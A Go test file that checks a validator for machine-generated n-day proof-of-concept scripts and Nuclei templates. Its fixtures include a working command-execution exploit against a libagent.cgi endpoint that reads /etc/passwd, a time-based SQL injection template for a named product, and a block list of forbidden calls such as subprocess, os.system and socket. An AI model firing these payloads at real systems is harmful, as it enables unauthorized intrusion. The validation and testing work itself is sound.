package nday

import (
	"strings"
	"testing"
)

const validPocFixture = `#!/usr/bin/env python3
import argparse
import json

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--proxy", default="")
    ap.add_argument("--timeout", type=int, default=10)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()
    print(json.dumps({"vulnerable": False, "evidence": "not triggered", "request": args.target}))

if __name__ == "__main__":
    main()
`

func TestStaticValidateAcceptsContract(t *testing.T) {
	got := StaticValidate(validPocFixture)
	if !got.OK || len(got.Errors) != 0 {
		t.Fatalf("valid fixture rejected: %+v", got)
	}
}

func TestStaticValidateRejectsForbiddenCalls(t *testing.T) {
	cases := []struct{ name, needle, code string }{
		{"subprocess", "subprocess", "import subprocess\n" + validPocFixture},
		{"os.system", "os.system", "import os\nos.system('id')\n" + validPocFixture},
		{"eval", "eval", "eval('1')\n" + validPocFixture},
		{"requests", "requests", "import requests\n" + validPocFixture},
		{"socket", "socket", "import socket\n" + validPocFixture},
		{"file write", "文件写入", "open('x','w')\n" + validPocFixture},
		{"hardcoded url", "硬编码", validPocFixture + "\n# https://evil.example.com\n"},
		{"hardcoded ip", "硬编码", validPocFixture + "\n# 10.0.0.5\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := StaticValidate(tc.code)
			if got.OK {
				t.Fatalf("forbidden code accepted: %s", tc.name)
			}
			if !containsAny(got.Errors, tc.needle) {
				t.Fatalf("errors = %v, want mention %q", got.Errors, tc.needle)
			}
		})
	}
}

// reportedUAPoc is a real generated POC that was rejected with
// "禁止硬编码 IP" even though the only dotted quad is the Chrome version in
// the document's User-Agent header.
const reportedUAPoc = `#!/usr/bin/env python3
# Compliance scaffold: replace REPLACE_* and the request constants only.
import argparse
import json
import ssl
import sys
import urllib.parse
import urllib.request


# REPLACE_REQUEST: method, path, headers, body from the document.
METHOD = "POST"
PATH = "/cgi-bin/libagent.cgi?type=J"
HEADERS = {
    "Content-Type": "application/json",
    "Cookie": "ctr_t=0; sid=123456789",
    "User-Agent": "Mozilla/5.0 (Knoppix; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
}
BODY = '{"O_": "A", "F_": "EXEC_CMD", "S_": 123456789, "P1_": {"Q": "cat /etc/passwd", "F": "EXEC_CMD"}, "V_": 1}'


def build_url(target: str, path: str) -> str:
    # The target is only allowed to come from --target.
    return urllib.parse.urljoin(target.rstrip("/") + "/", path.lstrip("/"))


def http_request(url: str, proxy: str, timeout: float):
    data = BODY.encode("utf-8") if isinstance(BODY, str) else BODY
    req = urllib.request.Request(url, data=data, headers=HEADERS, method=METHOD)
    handlers = []
    if proxy:
        handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
    handlers.append(urllib.request.HTTPSHandler(context=ssl._create_unverified_context()))
    opener = urllib.request.build_opener(*handlers)
    with opener.open(req, timeout=timeout) as resp:
        return resp.status, resp.read(1024 * 1024).decode("utf-8", "replace")


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--proxy", default="")
    parser.add_argument("--timeout", type=float, default=30)
    parser.add_argument("--json", action="store_true")
    args = parser.parse_args()

    result = {
        "vulnerable": False,
        "evidence": "not triggered",
        "request": "",
        "response_excerpt": "",
    }
    try:
        url = build_url(args.target, PATH)
        status, text = http_request(url, args.proxy, args.timeout)
        result["request"] = METHOD + " " + url
        result["response_excerpt"] = text[:500]
        # REPLACE_DETECTION: use detection.kind from the document.
        marker = "root:x:0:0"
        if status == 200 and marker in text:
            result["vulnerable"] = True
            result["evidence"] = "found marker: " + marker
        else:
            result["evidence"] = "marker not found; status=%s" % status
    except Exception as exc:
        result["evidence"] = "request failed: %s" % exc
        print(json.dumps(result, ensure_ascii=False))
        return 2
    print(json.dumps(result, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
`

func TestStaticValidateAcceptsVersionLikeUserAgent(t *testing.T) {
	got := StaticValidate(reportedUAPoc)
	if !got.OK || len(got.Errors) != 0 {
		t.Fatalf("legitimate POC with version-like User-Agent rejected: %+v", got)
	}
}

func TestStaticValidateStillRejectsHardcodedTargetIP(t *testing.T) {
	cases := []struct{ name, code string }{
		{"comment", validPocFixture + "\n# 10.0.0.5\n"},
		{"http.client", validPocFixture + "\nimport http.client\nconn = http.client.HTTPConnection(\"10.0.0.5\")\n"},
		{"scheme-relative", validPocFixture + "\nimport urllib.parse\nurl = urllib.parse.urljoin(\"x\", \"//10.0.0.5/x\")\n"},
		{"assignment", validPocFixture + "\nHOST = \"192.168.1.10\"\n"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := StaticValidate(tc.code)
			if got.OK || !containsAny(got.Errors, "硬编码 IP") {
				t.Fatalf("hardcoded target IP accepted: %+v", got)
			}
		})
	}
}

func TestStaticValidateRejectsMissingContract(t *testing.T) {
	cases := []struct{ name, code string }{
		{"no target", strings.ReplaceAll(validPocFixture, "--target", "--url")},
		{"no proxy", strings.ReplaceAll(validPocFixture, "--proxy", "--p")},
		{"no json flag", strings.ReplaceAll(validPocFixture, "--json", "--j")},
		{"no vulnerable key", strings.ReplaceAll(validPocFixture, `"vulnerable"`, `"vuln"`)},
		{"no evidence key", strings.ReplaceAll(validPocFixture, `"evidence"`, `"ev"`)},
		{"no argparse", strings.ReplaceAll(validPocFixture, "argparse", "sys.argv")},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := StaticValidate(tc.code)
			if got.OK {
				t.Fatalf("missing contract accepted: %s", tc.name)
			}
		})
	}
}

func TestStaticValidateRejectsOversize(t *testing.T) {
	if got := StaticValidate(validPocFixture + strings.Repeat("#", 65*1024)); got.OK {
		t.Fatal("oversize code accepted")
	}
	lines := validPocFixture + strings.Repeat("\n# x", 1600)
	if got := StaticValidate(lines); got.OK {
		t.Fatal("too many lines accepted")
	}
}

func containsAny(items []string, needle string) bool {
	for _, item := range items {
		if strings.Contains(item, needle) {
			return true
		}
	}
	return false
}

const validNucleiYAML = `id: ND003_yindazhihui-SysOrganization.ashx-sql
info:
  name: 银达汇智 SysOrganization.ashx SQL 注入
  author: ctf-pentest
  severity: high
  description: 延迟注入
  tags: sqli
http:
  - raw:
      - |
        GET /Module/Kernel/Controller/SysOrganization.ashx?Areaid=-1 HTTP/1.1
        Host: {{Hostname}}
    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "duration>=5"
`

func TestStaticValidateAllowsReCompile(t *testing.T) {
	got := StaticValidate(validPocFixture + "\nimport re\nRE = re.compile(r\"x\")\n")
	if !got.OK {
		t.Fatalf("re.compile rejected: %+v", got)
	}
}

func TestStaticValidateRejectsBuiltinCompile(t *testing.T) {
	got := StaticValidate(validPocFixture + "\ncompile(\"x\", \"<s>\", \"exec\")\n")
	if got.OK || !containsAny(got.Errors, "禁止使用 compile") {
		t.Fatalf("builtin compile accepted: %+v", got)
	}
}

func TestValidateNucleiYAMLAccept(t *testing.T) {
	got := ValidateNucleiYAML(validNucleiYAML)
	if !got.OK {
		t.Fatalf("valid nuclei yaml rejected: %+v", got)
	}
}

func TestValidateNucleiYAMLAcceptsRequestsKey(t *testing.T) {
	body := strings.Replace(validNucleiYAML, "http:\n", "requests:\n", 1)
	got := ValidateNucleiYAML(body)
	if !got.OK {
		t.Fatalf("requests-key yaml rejected: %+v", got)
	}
}

func TestValidateNucleiYAMLAcceptsScalarRaw(t *testing.T) {
	const body = `id: ND001_scalar
info:
  name: scalar raw
  severity: medium
http:
  - raw: |
      GET /x HTTP/1.1
      Host: {{Hostname}}
    matchers:
      - type: status
        status:
          - 200
`
	if got := ValidateNucleiYAML(body); !got.OK {
		t.Fatalf("scalar raw rejected: %+v", got)
	}
}

func TestValidateNucleiYAMLAcceptsScalarPath(t *testing.T) {
	const body = `id: ND002_scalar-path
info:
  name: scalar path
  severity: low
http:
  - method: GET
    path: "{{BaseURL}}/x"
    matchers:
      - type: word
        words:
          - ok
`
	if got := ValidateNucleiYAML(body); !got.OK {
		t.Fatalf("scalar path rejected: %+v", got)
	}
}

func TestValidateNucleiYAMLRejects(t *testing.T) {
	cases := []struct{ name, body, needle string }{
		{"missing id", strings.Replace(validNucleiYAML, "id: ND003_yindazhihui-SysOrganization.ashx-sql\n", "", 1), "id"},
		{"missing matchers", strings.Replace(validNucleiYAML, "    matchers-condition: and\n    matchers:\n      - type: dsl\n        dsl:\n          - \"duration>=5\"\n", "", 1), "matchers"},
		{"raw without hostname", strings.Replace(validNucleiYAML, "Host: {{Hostname}}", "Host: example.com", 1), "Hostname"},
		{"absolute url first line", strings.Replace(validNucleiYAML, "GET /Module/Kernel/Controller/SysOrganization.ashx?Areaid=-1 HTTP/1.1", "GET http://target.example/ HTTP/1.1", 1), "绝对 URL"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := ValidateNucleiYAML(tc.body)
			if got.OK {
				t.Fatalf("invalid nuclei yaml accepted: %s", tc.name)
			}
			if !containsAny(got.Errors, tc.needle) {
				t.Fatalf("errors = %v, want mention %q", got.Errors, tc.needle)
			}
		})
	}
}
